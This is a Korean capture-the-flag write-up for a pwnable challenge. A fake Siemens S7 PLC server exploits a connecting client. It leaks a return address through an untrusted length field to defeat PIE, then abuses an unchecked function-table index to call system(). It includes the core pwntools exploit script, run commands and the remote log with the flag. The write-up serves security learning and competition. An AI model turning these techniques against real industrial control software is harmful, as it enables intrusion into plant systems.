# The Impostor's Answer

- 분야: Pwnable
- 점수: 385
- 플래그: `LISATHON{th3_cl13nt_trusts_th3_plc}`
- 풀이 시각: 2026-12-12 09:58~10:01 KST, 원격 연결 1회
- 원본 기록: `pwn/impostors_answer/notes.md`, `pwn/impostors_answer/report.md`

## 문제 요약

원격의 S7 클라이언트(`s7online`)가 우리 쪽으로 접속해 온다. 우리가 PLC 역할로 응답해서 클라이언트를 공격하고 `/opt/s7/flag.txt`를 읽는 "악성 서버 대 클라이언트" 문제다. 바이너리는 PIE, Full RELRO, NX, 카나리가 모두 켜져 있고(Debian 12), 핸드아웃에 libc와 ld, Dockerfile이 들어 있다. 원격은 `ctf.schlisa.org:32549`.

## 핵심 원리

클라이언트가 서버(PLC)가 보낸 길이와 인덱스를 검증 없이 믿는다.

1. 정보 누출(스택 오버리드): `upload_block`은 Start upload 응답의 길이 문자열을 `strtol`한 값(v24, 64~0x2000)을 그대로 믿는다. 실제 받은 양(i)과 상관없이 스택 버퍼 `nptr[0x1000]`을 v24바이트만큼 hexdump한다. 4224(0x1080)바이트를 발표하고 0바이트만 보내면 `nptr+0x1048`에 있는 반환주소(main+0x132a)가 출력되어 PIE 베이스를 알 수 있다.
2. 제어 흐름 탈취(함수 테이블 인덱스 미검사): 블록이 `'p'`로 시작하고 0x40바이트 넘게 받으면 전역 `g+0x40`(0x90e0)에 복사하고 MC7 리스팅을 한다. opcode `'y'`(0x79)는 다음 바이트에서 88을 뺀 값을 함수 테이블 `g`(0x90a0, 8칸)의 인덱스로 검사 없이 쓰고, 인자로 블록+66을 넘긴다. 인덱스 9는 표 바로 뒤, 즉 우리 블록의 [8:16]을 가리킨다.
3. 바이너리가 `system@plt`(base+0x1070)를 import하고 있어서(S7ONLINE_PING용) libc 주소 없이 PIE 베이스만으로 `system("cat /opt/s7/flag.txt")`를 부를 수 있다.

## 풀이 과정

1. IDA로 `main`, `read_tpkt_raw`, `resp`, `upload_block`, `list_block`을 역분석했다. 통신 순서는 COTP CR → (우리) CC → Setup communication(ack_data 0xF0) → Read SZL(userdata, "Module :" 출력) → `upload_block("OB1")`, `upload_block("FB1")` → "done".
2. 가짜 PLC `solve.py`를 pwntools로 작성했다.
   - OB1 업로드: 0x1080바이트를 발표하고 블록은 비워 보낸다. 돌아온 hexdump에서 `nptr+0x1000` 이후, 하위 12비트가 `0x32a`인 8바이트 값을 찾아 `base = v - 0x132a`.
   - FB1 업로드: `'p'`로 시작하는 블록의 [8:16]에 `system@plt`, [64]에 `'y'`, [65]에 `88+9`, [66:]에 명령 문자열을 넣는다.
3. 로컬 Docker(`lisathon-ctf` 이미지, 핸드아웃 libc/ld)에서 재현하며 두 번 고쳤다.
   - 1차 실패: ld.so로 실행하면 PIE가 0x7f.. 영역에 매핑된다. 0x55 접두 검사를 빼고 "nptr+0x1048 위치, 하위 12비트 0x32a"로 판별하게 바꿨다.
   - 2차 실패: 발표 길이가 "96"처럼 두 자리면 param 길이가 11이 되어 "bad Start upload answer"가 난다. `zfill(4)`로 고쳤다.
   - 3차: 3/3 성공, 플레이스홀더 플래그 출력(`cap_local3.txt`).
4. 원격 1회 실행으로 플래그를 받았다(`cap_remote1.txt`).

핵심 코드(`solve.py` 발췌):

```python
# Stage 1: leak
ANN = 0x1080
dump = upload(ANN, b'')
for o in range(0, len(dump) - 7, 8):
    v = u64(dump[o:o + 8])
    if o >= 0x1000 and v & 0xfff == 0x32a and v > 0x10000:
        base = v - 0x132a
        break
system_plt = base + 0x1070

# Stage 2: function-table index -> system(cmd)
cmdz = CMD + b'\x00'
blk = bytearray(b'p'.ljust(max(0x60, 66 + len(cmdz)), b'\x00'))
blk[8:16] = p64(system_plt)
blk[64] = ord('y')
blk[65] = 88 + 9          # table index 9 -> g+0x48 == block+8
blk[66:66 + len(cmdz)] = cmdz
upload(len(blk), bytes(blk))
```

## 재현 명령

원격:

```bash
MSYS_NO_PATHCONV=1 docker run --rm -v "C:/dev/repos/ctf/pwn/impostors_answer:/work" -w /work lisathon-ctf:latest python3 solve.py REMOTE
```

로컬은 `REMOTE` 없이 실행한다. 이때 핸드아웃의 libc/ld를 컨테이너 안 `/opt/lib`에 복사해 두어야 한다(스크립트가 `/opt/lib/ld-linux-x86-64.so.2 --library-path /opt/lib`로 실행).

## 검증

원격 실행 로그 `cap_remote1.txt`:

```
[*] OB1 (_0800001A): 4224 bytes announced, 0 received
[+] ret addr at nptr+0x1048 = 0x7f29893af32a -> PIE base 0x7f29893ae000
[*] FB1 (_0E00001A): 96 bytes announced, 96 received
FB1: MC7 listing
      --- network 1 ---
LISATHON{th3_cl13nt_trusts_th3_plc}
```

로컬 플레이스홀더로 3/3 재현했다. ASLR 운에 기대지 않는 결정적 익스플로잇이다.

## 전체 스크립트

- `pwn/impostors_answer/solve.py`
- 누출 덤프: `pwn/impostors_answer/leak_dump.bin`
- 실행 로그: `cap_local1~3.txt`, `cap_remote1.txt`
